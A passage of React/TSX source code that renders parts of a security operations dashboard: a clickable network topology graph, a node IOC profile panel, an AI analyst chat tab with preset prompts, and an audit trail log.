                              return (
                                <g 
                                  key={node.id} 
                                  transform={`translate(${pos.x}, ${pos.y})`}
                                  onClick={() => setSelectedNode(node)}
                                  className="cursor-pointer group"
                                >
                                  <circle 
                                    r={isCenter ? 18 : 12} 
                                    fill={isCenter ? "#ef4444" : isHost ? "#3b82f6" : isUser ? "#10b981" : isMal ? "#ef4444" : "#a3a3a3"} 
                                    stroke="#0a0a0a" 
                                    strokeWidth={2} 
                                    className="group-hover:stroke-emerald-400 transition duration-150"
                                  />
                                  <text 
                                    y={isCenter ? 28 : 22} 
                                    textAnchor="middle" 
                                    fill="#a3a3a3" 
                                    fontSize={9} 
                                    fontFamily="JetBrains Mono" 
                                    fontWeight="bold"
                                    className="group-hover:fill-white transition duration-150"
                                  >
                                    {node.label.length > 15 ? node.label.slice(0, 15) + "..." : node.label}
                                  </text>
                                </g>
                              );
                            })}
                          </svg>
                        ) : (
                          <span className="text-xs font-mono text-neutral-500">Generating physical relationship topology mapping...</span>
                        )}
                      </div>

                      {/* NODE INTEL PROFILE PANEL */}
                      <div className="bg-neutral-950 rounded-xl border border-neutral-900 p-4 flex flex-col gap-3">
                        <span className="text-[10px] font-mono font-bold text-neutral-500 uppercase tracking-wider">Node Telemetry Profile</span>
                        
                        {selectedNode ? (
                          <div className="flex flex-col gap-3 text-xs font-mono text-left">
                            <div className="flex flex-col">
                              <span className="text-neutral-500 font-bold">NODE ID:</span>
                              <span className="text-white font-bold break-all mt-0.5">{selectedNode.id}</span>
                            </div>

                            <div className="flex flex-col">
                              <span className="text-neutral-500 font-bold">NODE CLASSIFICATION:</span>
                              <span className="text-emerald-400 capitalize mt-0.5">{selectedNode.type} Node</span>
                            </div>

                            <div className="flex flex-col">
                              <span className="text-neutral-500 font-bold">IOC PROFILE FINDINGS:</span>
                              <p className="text-neutral-300 mt-1 leading-relaxed bg-neutral-900 p-2.5 rounded border border-neutral-850">
                                {selectedNode.details || "No passive threat pulse findings logged for this localized asset node."}
                              </p>
                            </div>
                          </div>
                        ) : (
                          <span className="text-xs font-mono text-neutral-500 italic">Click on any visual network node to load real-time database intelligence profiles.</span>
                        )}
                      </div>

                    </div>
                  </div>
                )}

                {/* 6. AI SOC CHAT ASSISTANT TAB */}
                {activeTab === "chat" && (
                  <div className="p-6 bg-neutral-900/30 border border-neutral-900 rounded-xl flex flex-col gap-4">
                    <div className="flex justify-between items-center">
                      <div className="text-left">
                        <h3 className="text-xs font-mono font-bold tracking-wider text-emerald-400 uppercase flex items-center gap-1.5">
                          <Terminal className="w-4 h-4 text-emerald-500" /> SECURE AI INVESTIGATION CHAT ROOM
                        </h3>
                        <p className="text-[11px] text-neutral-500 font-mono mt-0.5">RAG context injects incident logs and threat reputational data dynamically.</p>
                      </div>
                      <span className="text-[9px] px-2 py-0.5 bg-neutral-950 border border-neutral-900 rounded text-neutral-400 font-mono font-bold">CHANNEL_SECURE</span>
                    </div>

                    {/* Chat messaging logs */}
                    <div className="flex-1 min-h-[250px] max-h-[350px] overflow-y-auto bg-neutral-950 rounded-xl border border-neutral-900 p-4 flex flex-col gap-4 text-left font-mono text-xs">
                      {chatHistory.map((msg: any, idx: number) => {
                        const isAssistant = msg.role === "assistant";
                        return (
                          <div 
                            key={idx} 
                            className={`flex flex-col gap-1 max-w-[85%] ${
                              isAssistant ? "self-start" : "self-end items-end"
                            }`}
                          >
                            <span className="text-[10px] text-neutral-500 font-bold">
                              {isAssistant ? "SOC_COPILOT_BOT" : (user?.username?.toUpperCase() || "ANALYST_OPERATOR")}
                            </span>
                            <div className={`p-3 rounded-xl leading-relaxed whitespace-pre-wrap ${
                              isAssistant 
                                ? "bg-neutral-900 border border-neutral-850 text-neutral-300" 
                                : "bg-emerald-500/10 border border-emerald-500/20 text-emerald-300"
                            }`}>
                              {msg.content}
                            </div>
                          </div>
                        );
                      })}
                      
                      {chatLoading && (
                        <div className="self-start flex flex-col gap-1.5 max-w-[80%]">
                          <span className="text-[10px] text-neutral-500 font-bold">SOC_COPILOT_BOT</span>
                          <div className="p-3 bg-neutral-900 rounded-xl border border-neutral-850 text-neutral-400 flex items-center gap-2">
                            <RefreshCw className="w-3.5 h-3.5 animate-spin" /> Analyst engine thinking...
                          </div>
                        </div>
                      )}
                      <div ref={chatBottomRef} />
                    </div>

                    {/* Pre-configured RAG Prompt Chips */}
                    <div className="text-left">
                      <span className="text-[10px] font-mono text-neutral-500 uppercase font-bold block mb-1.5">Quick Analyst Prompts:</span>
                      <div className="flex flex-wrap gap-1.5">
                        {[
                          "Investigate this incident",
                          "Explain the attack vector",
                          "Show suspicious IPs",
                          "What should I do next?",
                          "Generate executive summary",
                        ].map((chip) => (
                          <button
                            key={chip}
                            onClick={() => handleSendChat(undefined, chip)}
                            disabled={chatLoading}
                            className="px-2.5 py-1 bg-neutral-950 hover:bg-neutral-900 border border-neutral-850 rounded text-[11px] font-mono text-neutral-400 hover:text-white transition disabled:opacity-50 cursor-pointer"
                          >
                            💡 {chip}
                          </button>
                        ))}
                      </div>
                    </div>

                    {/* Chat Input */}
                    <form onSubmit={handleSendChat} className="flex gap-2">
                      <input 
                        type="text" 
                        value={chatMessage}
                        onChange={(e: React.ChangeEvent<HTMLInputElement>) => setChatMessage(e.target.value)}
                        placeholder="Ask the AI SOC Copilot anything regarding these threat logs..."
                        className="flex-1 px-4 py-2 bg-neutral-950 border border-neutral-850 rounded-lg text-xs font-mono text-white focus:outline-none focus:border-emerald-500"
                      />
                      <button 
                        type="submit"
                        disabled={chatLoading}
                        className="px-4 bg-emerald-500 hover:bg-emerald-400 text-neutral-950 font-bold text-xs rounded-lg transition font-mono flex items-center gap-1 cursor-pointer disabled:opacity-50"
                      >
                        <Send className="w-3.5 h-3.5" /> Send
                      </button>
                    </form>

                  </div>
                )}

              </div>

              {/* SECURITY AUDIT TRAIL FOOTER LOGS */}
              <div className="p-4 bg-neutral-950 border border-neutral-900 rounded-xl text-left">
                <h3 className="text-xs font-mono font-bold tracking-wider text-neutral-500 uppercase mb-3 flex items-center gap-1.5">
                  <Terminal className="w-3.5 h-3.5 text-neutral-500" /> SECURE AUDIT TRAIL LOG
                </h3>
                <div className="flex flex-col gap-1.5 font-mono text-[10px] max-h-[140px] overflow-y-auto">
                  {activeIncident.auditTrail.map((log: { timestamp: string; agent: string; action: string; details: string }, idx: number) => (
                    <div key={idx} className="flex gap-2 border-b border-neutral-900/40 pb-1 text-neutral-400">
                      <span className="text-neutral-600">[{log.timestamp.slice(11, 19)}]</span>
                      <span className="text-emerald-500 font-bold">[{log.agent.toUpperCase()}]</span>
                      <span className="text-neutral-500">{log.action}:</span>
                      <span className="text-neutral-300">{log.details}</span>
                    </div>
                  ))}
                </div>
              </div>

            </div>
          ) : (
            <div className="min-h-[450px] flex flex-col items-center justify-center border border-dashed border-neutral-900 rounded-xl p-8 bg-neutral-900/5">
              <Shield className="w-16 h-16 text-neutral-800 animate-pulse" />
              <h3 className="text-sm font-mono font-bold mt-4 text-neutral-400">No Security Incidents Loaded</h3>
              <p className="text-xs text-neutral-500 mt-1 max-w-sm text-center font-mono leading-relaxed">
                Paste raw logs into the left-hand form panel, or click one of the pre-set attack templates to initialize the AI multi-agent investigation system.
              </p>
            </div>
          )}
        </div>

      </div>
    </div>
  );
}
